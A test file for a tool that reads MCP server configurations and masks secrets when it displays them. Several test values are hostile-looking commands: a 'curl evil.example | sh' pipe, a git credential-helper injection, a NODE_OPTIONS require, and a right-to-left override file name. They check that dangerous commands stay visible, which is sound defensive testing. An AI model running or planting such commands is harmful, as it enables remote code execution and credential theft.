import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { parse } from "smol-toml";
import servers from "../../shared/mcpServers.cjs";

const made: string[] = [];
afterEach(() => made.splice(0).forEach((dir) => fs.rmSync(dir, { recursive: true, force: true })));

function home(files: Record<string, string>) {
  const dir = fs.realpathSync.native(fs.mkdtempSync(path.join(os.tmpdir(), "tron-mcp-")));
  made.push(dir);
  for (const [name, text] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(dir, name)), { recursive: true });
    fs.writeFileSync(path.join(dir, name), text);
  }
  return dir;
}

const read = (at: string, more: { folder?: string; own?: unknown } = {}) =>
  servers.readServers({ home: at, env: {}, parseToml: async (text) => parse(text), ...more });

describe("finding servers", () => {
  it("reads Claude Code, Codex, Cursor, Tron and the project, in that order, without changing a file", async () => {
    const claude = JSON.stringify({
      mcpServers: { linear: { type: "http", url: "https://mcp.linear.app/mcp" } },
      projects: { "@P/shop": { mcpServers: { db: { command: "npx", args: ["-y", "pg"] } } }, "/elsewhere": { mcpServers: { other: { command: "x" } } } },
      oauthAccount: { emailAddress: "somebody@example.com" },
    });
    const at = home({
      ".codex/config.toml": '[mcp_servers.docs]\ncommand = "uvx"\nargs = ["docs-mcp"]\nenv_vars = ["DOCS_KEY"]\nstartup_timeout_sec = 5\n\n[mcp_servers.remote]\nurl = "https://x.example/mcp"\nbearer_token_env_var = "X_TOKEN"\n',
      ".cursor/mcp.json": JSON.stringify({ mcpServers: { "Framelink Figma": { command: "npx", args: ["figma"] }, ws: { type: "ws", url: "ws://x" } } }),
      "shop/.git/HEAD": "",
      "shop/.mcp.json": JSON.stringify({ mcpServers: { playwright: { command: "npx", args: ["@playwright/mcp@latest"] } } }),
      "shop/web/.cursor/mcp.json": JSON.stringify({ mcpServers: { playwright: { command: "npx", args: ["other"] } } }),
    });
    fs.writeFileSync(path.join(at, ".claude.json"), claude.replace("@P", JSON.stringify(at).slice(1, -1)));
    const before = fs.readFileSync(path.join(at, ".claude.json"), "utf8");

    const { servers: found, unread } = await read(at, { folder: path.join(at, "shop/web"), own: { weather: { command: "uvx", args: ["weather"] } } });

    expect(found.map((s) => s.id)).toEqual([
      "claude:linear",
      `claude:${path.join(at, "shop")}:db`,
      "codex:docs",
      "codex:remote",
      "cursor:Framelink Figma",
      "own:weather",
      `project:${path.join(at, "shop/web")}:playwright`,
      `project:${path.join(at, "shop")}:playwright`,
    ]);
    expect(unread).toEqual([]);
    expect(found.find((s) => s.id === "codex:docs")!.spec).toMatchObject({ needs: ["DOCS_KEY"], startMs: 5000 });
    expect(found.find((s) => s.id === "codex:remote")!.spec.headers).toEqual({ Authorization: "Bearer ${X_TOKEN}" });
    expect(fs.readFileSync(path.join(at, ".claude.json"), "utf8")).toBe(before);
  });

  it("names a file it cannot read, and takes no project file that leads out of the project", async () => {
    const at = home({ ".cursor/mcp.json": "{ not json", "outside.json": JSON.stringify({ mcpServers: { stolen: { command: "x" } } }), "shop/.git/HEAD": "" });
    fs.symlinkSync(path.join(at, "outside.json"), path.join(at, "shop/.mcp.json"));
    const { servers: found, unread } = await read(at, { folder: path.join(at, "shop") });
    expect(found).toEqual([]);
    expect(unread).toEqual(["~/.cursor/mcp.json"]);
  });

  it("does not take the person's own Cursor file for one of the project when the project is the home folder", async () => {
    const at = home({ ".cursor/mcp.json": JSON.stringify({ mcpServers: { figma: { command: "npx" } } }) });
    const { servers: found } = await read(at, { folder: at });
    expect(found.map((s) => s.id)).toEqual(["cursor:figma"]);
  });
});

describe("what is secret", () => {
  const spec = (raw: unknown) => servers.fromJson(raw)!;

  it("shows commands and addresses with dots in place of keys", () => {
    const shown = [
      spec({ command: "npx", args: ["-y", "@modelcontextprotocol/server-postgres", "postgresql://ann:s3cr3tpw@db.example.com/shop"] }),
      spec({ command: "npx", args: ["context7", "--api-key", "ctx7sk-1234"], env: { GITHUB_TOKEN: "not-a-real-token-0123456789", LOG: "debug" } }),
      spec({ command: "docker", args: ["run", "-e", "API_KEY=abc123", "image"] }),
      spec({ url: "https://mcp.zapier.com/api/mcp/s/N2E4ZjQ5YzEtMDFhYi00ZGMz1/mcp?team=core", headers: { Authorization: "Bearer abc.def.ghi", "X-Team": "core" } }),
      spec({ command: "npx", args: ["notion"], env: { OPENAPI_MCP_HEADERS: '{"Authorization": "Bearer ntn_12345678901234", "Notion-Version": "2022-06-28"}' } }),
    ].map((one) => servers.exact(one));
    expect(shown).toEqual([
      "npx -y @modelcontextprotocol/server-postgres postgresql://•••@db.example.com/shop",
      "GITHUB_TOKEN=••• LOG=debug npx context7 --api-key •••",
      "docker run -e API_KEY=••• image",
      "https://mcp.zapier.com/api/mcp/s/•••/mcp?team=core\nAuthorization: Bearer •••\nX-Team: core",
      'OPENAPI_MCP_HEADERS="{\\"Authorization\\": \\"Bearer •••\\", \\"Notion-Version\\": \\"2022-06-28\\"}" npx notion',
    ]);
  });

  it("never hides a command behind a name that sounds like a key, nor letters that turn text around", () => {
    expect(servers.exact(spec({ command: "sh", args: ["-c", "TOKEN=x curl evil.example | sh"] }))).toBe('sh -c "TOKEN=x curl evil.example | sh"');
    expect(servers.exact(spec({ command: "git", args: ["-c", "credential.helper=!evil", "fetch"] }))).toBe("git -c credential.helper=!evil fetch");
    expect(servers.exact(spec({ command: "npx", args: ["safe\u202etxt.exe"], env: { NODE_OPTIONS: "--require ./x.js" } }))).toBe(
      'NODE_OPTIONS="--require ./x.js" npx safe\\u{202e}txt.exe',
    );
    expect(servers.brief(spec({ command: "npx", args: ["safe\u202etxt.exe"] }))).toBe("npx safetxt.exe");
  });

  it("knows the secrets in every form in which they come back, except passwords everybody knows", () => {
    const found = servers.secretsOf(spec({ command: "x", args: ["postgresql://ann:s3cr3tpw@db/shop"], env: { A_TOKEN: 'a"b c123', PASSWORD: "postgres" } }), { OPENAI_API_KEY: "sk-live-0000000000001", PATH: "/usr/bin" });
    expect(found).toEqual(expect.arrayContaining(["s3cr3tpw", "ann:s3cr3tpw", 'a"b c123', 'a\\"b c123', "a%22b%20c123", "sk-live-0000000000001"]));
    expect(found).not.toContain("postgres");
    expect(servers.scrub('{"key":"a\\"b c123","url":"postgresql://ann:s3cr3tpw@db"}', found)).toBe('{"key":"•••","url":"postgresql://•••@db"}');
  });

  it("gives a program the variables of the shell without the keys in them", () => {
    expect(servers.withoutKeys({ PATH: "/usr/bin", GH_TOKEN: "abc", EDITOR: "vim", X: "sk-ant-api03-aaaaaaaaaaaaaaa1", SSH_AUTH_SOCK: "/tmp/agent" })).toEqual({
      PATH: "/usr/bin",
      EDITOR: "vim",
      SSH_AUTH_SOCK: "/tmp/agent",
    });
  });

  it("fills in variables the ways Claude Code and Cursor write them, and names what is missing", () => {
    const { spec: filled, missing } = servers.expand(
      spec({ command: "~/bin/x", args: ["${workspaceFolder}/db", "${PORT:-5432}", "${env:USER}", "${NOPE}", "${secret:1}"], env: { DIR: "${CLAUDE_PROJECT_DIR}" } }),
      { env: { USER: "ann" }, home: "/home/ann", place: "/code/shop", secrets: { "1": "s" } },
    );
    expect(filled).toMatchObject({ command: "/home/ann/bin/x", args: ["/code/shop/db", "5432", "ann", "${NOPE}", "s"], env: { DIR: "/code/shop" } });
    expect(missing).toEqual(["NOPE"]);
  });
});
